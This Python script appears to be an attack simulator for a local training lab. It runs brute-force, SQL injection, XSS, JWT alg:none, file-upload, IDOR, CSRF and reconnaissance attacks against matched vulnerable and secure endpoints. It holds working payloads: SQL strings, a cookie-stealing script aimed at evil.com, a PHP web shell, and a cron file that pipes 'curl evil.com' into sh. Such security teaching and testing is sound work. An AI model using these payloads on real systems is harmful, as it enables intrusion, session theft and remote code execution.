"""
AuthGuard Ethical Attack Simulator — ALL MODULES
──────────────────────────────────────────────────
Runs controlled attacks against your own local Docker lab.
Each attack shows: what was tried, how it was blocked, what the log says.

Usage:
  python simulate.py                    # Interactive menu
  python simulate.py --module sqli      # All SQLi attacks
  python simulate.py --module xss
  python simulate.py --module jwt
  python simulate.py --module upload
  python simulate.py --module idor
  python simulate.py --module csrf
  python simulate.py --module recon
  python simulate.py --module auth
  python simulate.py --all              # Everything
"""

import asyncio
import argparse
import json
import os
import io
import time
from colorama import Fore, Style, init

import httpx

init(autoreset=True)

BASE = os.getenv("TARGET_URL", "http://backend:3001")

# ── UI Helpers ────────────────────────────────────────────
def banner(module, title):
    print(f"\n{Fore.CYAN}{'═'*60}")
    print(f"  ⚔️  [{module.upper()}] {title}")
    print(f"{'═'*60}{Style.RESET_ALL}")

def attack(name):   print(f"\n{Fore.YELLOW}  🎯 {name}{Style.RESET_ALL}")
def blocked(msg):   print(f"  {Fore.GREEN}🛡️  BLOCKED: {msg}{Style.RESET_ALL}")
def passed(msg):    print(f"  {Fore.RED}❌ PASSED (vulnerable): {msg}{Style.RESET_ALL}")
def info(msg):      print(f"  {Fore.BLUE}ℹ️  {msg}{Style.RESET_ALL}")
def show(label, val): print(f"  {Fore.WHITE}{label}: {Fore.MAGENTA}{str(val)[:120]}{Style.RESET_ALL}")

async def req(client, method, path, **kwargs):
    try:
        r = await getattr(client, method)(f"{BASE}{path}", **kwargs)
        return r.status_code, r.json() if "application/json" in r.headers.get("content-type","") else {"text": r.text[:300]}
    except Exception as e:
        return 0, {"error": str(e)}

# ═══════════════════════════════════════════════════════════
# MODULE 1 — AUTH
# ═══════════════════════════════════════════════════════════
async def attack_auth():
    banner("auth", "Authentication Defense Bypass Attempts")
    async with httpx.AsyncClient(timeout=10) as c:

        attack("Brute Force — Direct API spam without hold/captcha")
        for i in range(1, 6):
            sc, data = await req(c, "post", "/api/auth/login", json={
                "email": "victim@test.com", "password": f"wrong{i}",
                "holdToken": "00000000-0000-0000-0000-000000000000",
                "holdDurationMs": 5000,
                "captchaPassToken": "00000000-0000-0000-0000-000000000000",
            })
            if sc == 429:
                blocked(f"Rate limited after attempt #{i}"); break
            elif sc in (400, 401):
                blocked(f"Attempt #{i} — {data.get('error','')}")
            else:
                passed(f"Attempt #{i} got {sc}")

        attack("Hold Button Bypass — Submit with 50ms (below 1800ms min)")
        sc, tok = await req(c, "get", "/api/auth/hold-token")
        sc, data = await req(c, "post", "/api/auth/login", json={
            "email": "test@test.com", "password": "pass",
            "holdToken": tok.get("holdToken","fake"),
            "holdDurationMs": 50,
            "captchaPassToken": "fake",
        })
        if sc == 400 and "hold" in data.get("error","").lower():
            blocked(f"Hold duration 50ms < 1800ms: {data['error']}")
        else:
            passed(f"{sc}: {data.get('error','')}")

# ═══════════════════════════════════════════════════════════
# MODULE 2 — SQL INJECTION
# ═══════════════════════════════════════════════════════════
async def attack_sqli():
    banner("sqli", "SQL Injection Attacks")
    async with httpx.AsyncClient(timeout=10) as c:

        payloads = [
            ("Classic OR bypass",    "' OR '1'='1",       "wrongpass"),
            ("UNION SELECT dump",    "admin'--",           "x"),
            ("Drop table attempt",   "x'; DROP TABLE users;--", "y"),
            ("Comment injection",    "admin'/*",           "anything"),
            ("Boolean blind",        "' OR 1=1--",         "x"),
        ]

        attack("Against VULNERABLE endpoint (raw string interpolation)")
        for label, uname, pwd in payloads:
            sc, data = await req(c, "post", "/api/sqli/vulnerable",
                json={"username": uname, "password": pwd})
            rows = data.get("results", [])
            if rows:
                passed(f"{label} → Got {len(rows)} row(s): {[r.get('username') for r in rows]}")
            else:
                info(f"{label} → No rows returned (but not blocked)")
            show("Query", data.get("query",""))

        attack("Against SECURE endpoint (parameterized query + Joi validation)")
        for label, uname, pwd in payloads:
            sc, data = await req(c, "post", "/api/sqli/secure",
                json={"username": uname, "password": pwd})
            if sc in (400, 403) or data.get("blocked"):
                blocked(f"{label} — {data.get('reason', data.get('error',''))}")
            else:
                show("Defense", data.get("defense",""))

        attack("UNION-based search injection (vulnerable)")
        sc, data = await req(c, "get", "/api/sqli/vulnerable-search",
            params={"name": "' UNION SELECT username,password,role,secret,id FROM users--"})
        results = data.get("results", [])
        if results:
            passed(f"UNION dump succeeded — {len(results)} rows: {results}")
        show("Query", data.get("query",""))

        attack("UNION-based search injection (secure)")
        sc, data = await req(c, "get", "/api/sqli/secure-search",
            params={"name": "' UNION SELECT username,password,role,secret,id FROM users--"})
        if data.get("blocked"):
            blocked(f"Pattern detected: {data.get('reason','')}")

# ═══════════════════════════════════════════════════════════
# MODULE 3 — XSS
# ═══════════════════════════════════════════════════════════
async def attack_xss():
    banner("xss", "Cross-Site Scripting Attacks")
    async with httpx.AsyncClient(timeout=10) as c:

        xss_payloads = [
            ("Script tag",        "<script>alert('XSS')</script>"),
            ("IMG onerror",       "<img src=x onerror=alert(1)>"),
            ("JS protocol",       "<a href='javascript:alert(1)'>click</a>"),
            ("SVG onload",        "<svg onload=alert(document.cookie)>"),
            ("Iframe injection",  "<iframe src='http://evil.com'></iframe>"),
            ("Cookie steal",      "<script>document.location='http://evil.com?c='+document.cookie</script>"),
        ]

        attack("Stored XSS — VULNERABLE endpoint")
        for label, payload in xss_payloads[:3]:
            sc, data = await req(c, "post", "/api/xss/comment/vulnerable",
                json={"author": "Attacker", "content": payload})
            if data.get("isXSSDetected"):
                passed(f"{label} stored (not blocked): {payload[:50]}")
            else:
                info(f"{label} — {data.get('warning','')}")

        attack("Stored XSS — SECURE endpoint")
        for label, payload in xss_payloads[:3]:
            sc, data = await req(c, "post", "/api/xss/comment/secure",
                json={"author": "Attacker", "content": payload})
            if data.get("blocked"):
                blocked(f"{label} — {data.get('reason','')}")
            else:
                show("Encoded output", data.get("comment",{}).get("content",""))

        attack("Reflected XSS — VULNERABLE")
        sc, data = await req(c, "get", "/api/xss/reflected/vulnerable",
            params={"search": "<script>alert('reflected')</script>"})
        if data.get("text",""):
            passed(f"Script reflected in HTML response")

        attack("Reflected XSS — SECURE")
        sc, data = await req(c, "get", "/api/xss/reflected/secure",
            params={"search": "<script>alert(1)</script>"})
        if data.get("blocked"):
            blocked(f"XSS in reflected input: {data.get('reason','')}")

# ═══════════════════════════════════════════════════════════
# MODULE 4 — JWT
# ═══════════════════════════════════════════════════════════
async def attack_jwt():
    banner("jwt", "JWT Security Attacks")
    async with httpx.AsyncClient(timeout=10) as c:

        attack("Issue legitimate token pair")
        sc, data = await req(c, "post", "/api/jwt/issue", json={"userId": "1", "role": "user"})
        access = data.get("accessToken", "")
        refresh = data.get("refreshToken", "")
        show("Access token (15m)", access[:60] + "...")
        show("Refresh token (7d)", refresh[:60] + "...")

        attack("alg:none attack — Craft unsigned admin token")
        import base64
        header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b"=").decode()
        payload_b64 = base64.urlsafe_b64encode(b'{"sub":"admin","role":"admin","type":"access"}').rstrip(b"=").decode()
        alg_none_token = f"{header}.{payload_b64}."
        sc, data = await req(c, "post", "/api/jwt/attack/alg-none", json={"token": alg_none_token})
        if data.get("blocked"):
            blocked(f"alg:none rejected: {data.get('defense','')}")
        else:
            passed("alg:none token accepted!")

        attack("Weak secret brute-force simulation")
        sc, data = await req(c, "post", "/api/jwt/attack/weak-secret", json={})
        if data.get("cracked"):
            passed(f"Weak secret cracked: '{data.get('crackedWith')}' — token grants admin!")
        show("Defense", data.get("defense", ""))
        show("Strong secret example", data.get("strongSecretExample", ""))

        attack("Refresh token rotation — replay old token after rotation")
        sc, data = await req(c, "post", "/api/jwt/refresh", json={"refreshToken": refresh})
        new_refresh = data.get("refreshToken", "")
        show("Rotated", f"Old JTI: {data.get('previousJti','')[:20]}...")

        # Try to replay the old refresh token
        sc, data = await req(c, "post", "/api/jwt/refresh", json={"refreshToken": refresh})
        if sc == 401:
            blocked(f"Replay of old refresh token: {data.get('error','')}")
        else:
            passed("Old refresh token still works — no rotation!")

# ═══════════════════════════════════════════════════════════
# MODULE 5 — FILE UPLOAD
# ═══════════════════════════════════════════════════════════
async def attack_upload():
    banner("upload", "Malicious File Upload Attacks")
    async with httpx.AsyncClient(timeout=15) as c:

        attack("PHP Web Shell upload — VULNERABLE endpoint")
        shell_content = b"<?php system($_GET['cmd']); ?>"
        files = {"file": ("evil.php", io.BytesIO(shell_content), "application/octet-stream")}
        try:
            r = await c.post(f"{BASE}/api/upload/vulnerable", files=files)
            data = r.json()
            if data.get("isDangerous"):
                passed(f".php webshell uploaded without blocking! Saved as: {data.get('filename')}")
            else:
                info(str(data))
        except Exception as e:
            info(f"Upload error: {e}")

        attack("PHP Web Shell upload — SECURE endpoint")
        files = {"file": ("evil.php", io.BytesIO(shell_content), "application/octet-stream")}
        try:
            r = await c.post(f"{BASE}/api/upload/secure", files=files)
            data = r.json()
            if data.get("blocked"):
                blocked(f".php blocked: {data.get('reason','')}")
        except Exception as e:
            info(f"Upload error: {e}")

        attack("MIME spoofing — Rename .php to .jpg (Content-Type: image/jpeg)")
        files = {"file": ("evil.php.jpg", io.BytesIO(shell_content), "image/jpeg")}
        try:
            r = await c.post(f"{BASE}/api/upload/secure", files=files)
            data = r.json()
            if data.get("blocked"):
                blocked(f"MIME spoof blocked: {data.get('reason','')}")
            else:
                passed(f"MIME spoof succeeded: {data}")
        except Exception as e:
            info(f"Upload error: {e}")

        attack("Path traversal in filename")
        evil_name = "../../../etc/cron.d/evil"
        files = {"file": (evil_name, io.BytesIO(b"* * * * * root curl evil.com|sh"), "text/plain")}
        try:
            r = await c.post(f"{BASE}/api/upload/secure", files=files)
            data = r.json()
            if data.get("blocked"):
                blocked(f"Path traversal blocked: {data.get('reason','')}")
            else:
                show("Saved as (UUID renamed)", data.get("savedAs",""))
                info("UUID rename prevents path traversal even if not blocked")
        except Exception as e:
            info(f"Upload error: {e}")

# ═══════════════════════════════════════════════════════════
# MODULE 6 — IDOR
# ═══════════════════════════════════════════════════════════
async def attack_idor():
    banner("idor", "Insecure Direct Object Reference Attacks")
    async with httpx.AsyncClient(timeout=10) as c:

        attack("IDOR — Access other user's profile (vulnerable)")
        sc, data = await req(c, "get", "/api/idor/vulnerable/profile/3", params={"userId": "1"})
        if data.get("isIDOR"):
            passed(f"Accessed admin profile as user 1! SSN: {data['data'].get('ssn')} Balance: {data['data'].get('balance')}")

        attack("IDOR — Access other user's profile (secure)")
        sc, data = await req(c, "get", "/api/idor/secure/profile/3", params={"userId": "1"})
        if data.get("blocked"):
            blocked(f"IDOR blocked: {data.get('reason','')}")

        attack("IDOR — Access other user's order (vulnerable)")
        sc, data = await req(c, "get", "/api/idor/vulnerable/order/102", params={"userId": "1"})
        if data.get("isIDOR"):
            passed(f"User 1 accessed user 2's order: {data.get('order',{})}")

        attack("IDOR — Access other user's order (secure)")
        sc, data = await req(c, "get", "/api/idor/secure/order/102", params={"userId": "1"})
        if data.get("blocked"):
            blocked(f"Order IDOR blocked: {data.get('reason','')}")

        attack("Mass Assignment — Privilege escalation via role field (vulnerable)")
        sc, data = await req(c, "post", "/api/idor/mass-assignment/vulnerable",
            json={"role": "admin", "balance": 999999}, params={"userId": "2"})
        if data.get("isAttack"):
            passed(f"Role escalated to admin via mass assignment! User: {data.get('updatedUser',{})}")

        attack("Mass Assignment — Privilege escalation (secure)")
        sc, data = await req(c, "post", "/api/idor/mass-assignment/secure",
            json={"role": "admin", "balance": 999999}, params={"userId": "2"})
        if data.get("blocked"):
            blocked(f"Mass assignment blocked: {data.get('reason','')}")

# ═══════════════════════════════════════════════════════════
# MODULE 7 — CSRF
# ═══════════════════════════════════════════════════════════
async def attack_csrf():
    banner("csrf", "CSRF Attack Simulation")
    async with httpx.AsyncClient(timeout=10) as c:

        attack("CSRF — Forged bank transfer from evil.com (vulnerable)")
        sc, data = await req(c, "post", "/api/csrf/transfer/vulnerable",
            json={"to": "attacker@evil.com", "amount": 5000},
            headers={"Origin": "http://evil-site.com"})
        if data.get("transferred"):
            passed(f"Transfer executed from evil.com: ${data.get('amount')} → {data.get('to')}")

        attack("CSRF — Forged transfer (secure) — no CSRF token")
        sc, data = await req(c, "post", "/api/csrf/transfer/secure",
            json={"to": "attacker@evil.com", "amount": 5000},
            headers={"Origin": "http://evil-site.com"})
        if data.get("blocked"):
            blocked(f"CSRF blocked: {data.get('reason','')}")

        attack("CSRF — Get token then use it correctly (should work)")
        sc, tok = await req(c, "get", "/api/csrf/token")
        csrf_token = tok.get("csrfToken","")
        session_id = tok.get("sessionId","")
        sc, data = await req(c, "post", "/api/csrf/transfer/secure",
            json={"to": "friend@test.com", "amount": 50},
            headers={
                "X-CSRF-Token": csrf_token,
                "X-Session-ID": session_id,
                "Origin": "http://localhost:5173",
            })
        if data.get("transferred"):
            info(f"Legitimate transfer with valid CSRF token: ${data.get('amount')} — {data.get('defense','')}")

# ═══════════════════════════════════════════════════════════
# MODULE 8 — RECON
# ═══════════════════════════════════════════════════════════
async def attack_recon():
    banner("recon", "Reconnaissance & Enumeration Attacks")
    async with httpx.AsyncClient(timeout=10) as c:

        attack("Error disclosure — verbose stack trace leak (vulnerable)")
        sc, data = await req(c, "get", "/api/recon/error/verbose")
        if data.get("stack"):
            passed(f"Stack trace leaked! Contains: {data.get('error','')[:80]}")
            show("Config leaked", data.get("config",{}))

        attack("Error disclosure — secure generic error (secure)")
        sc, data = await req(c, "get", "/api/recon/error/secure")
        if data.get("errorId"):
            blocked(f"Only error ID returned: {data.get('errorId','')[:20]}... — stack hidden")

        attack("User enumeration — different error messages (vulnerable)")
        for email in ["alice@lab.local", "nonexistent@fake.com"]:
            sc, data = await req(c, "post", "/api/recon/enumerate/vulnerable", json={"email": email})
            show(f"Email: {email}", data.get("message",""))

        attack("User enumeration — same message always (secure)")
        for email in ["alice@lab.local", "nonexistent@fake.com"]:
            sc, data = await req(c, "post", "/api/recon/enumerate/secure", json={"email": email})
            show(f"Email: {email}", data.get("message",""))
        blocked("Both emails return identical message — enumeration impossible")

        attack("Honeypot scanning — common paths attackers probe")
        for path in ["/api/recon/admin", "/api/recon/wp-admin", "/api/recon/env", "/api/recon/phpmyadmin"]:
            sc, data = await req(c, "get", path)
            if data.get("honeypot"):
                blocked(f"Honeypot triggered: {data.get('triggered')} — access logged")

        attack("Server fingerprinting — version headers (vulnerable)")
        r = await httpx.AsyncClient(timeout=5).get(f"{BASE}/api/recon/headers/vulnerable")
        version_headers = {k:v for k,v in r.headers.items() if k.lower() in ["x-powered-by","server","x-aspnet-version"]}
        if version_headers:
            passed(f"Version headers exposed: {version_headers}")

# ═══════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════
MODULES = {
    "auth":   attack_auth,
    "sqli":   attack_sqli,
    "xss":    attack_xss,
    "jwt":    attack_jwt,
    "upload": attack_upload,
    "idor":   attack_idor,
    "csrf":   attack_csrf,
    "recon":  attack_recon,
}

async def run_all():
    for name, fn in MODULES.items():
        await fn()
        await asyncio.sleep(0.5)
    print(f"\n{Fore.CYAN}{'═'*60}")
    print(f"  ✅ All attack simulations complete!")
    print(f"  📊 Dashboard: http://localhost:5173/dashboard")
    print(f"  📧 MailHog:   http://localhost:8025")
    print(f"  🤖 LLM Agent: http://localhost:5050/summary")
    print(f"{'═'*60}{Style.RESET_ALL}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="AuthGuard Attack Simulator")
    parser.add_argument("--module", choices=list(MODULES.keys()), help="Run one module")
    parser.add_argument("--all", action="store_true", help="Run all modules")
    args = parser.parse_args()

    if args.all or not args.module:
        asyncio.run(run_all())
    else:
        asyncio.run(MODULES[args.module]())
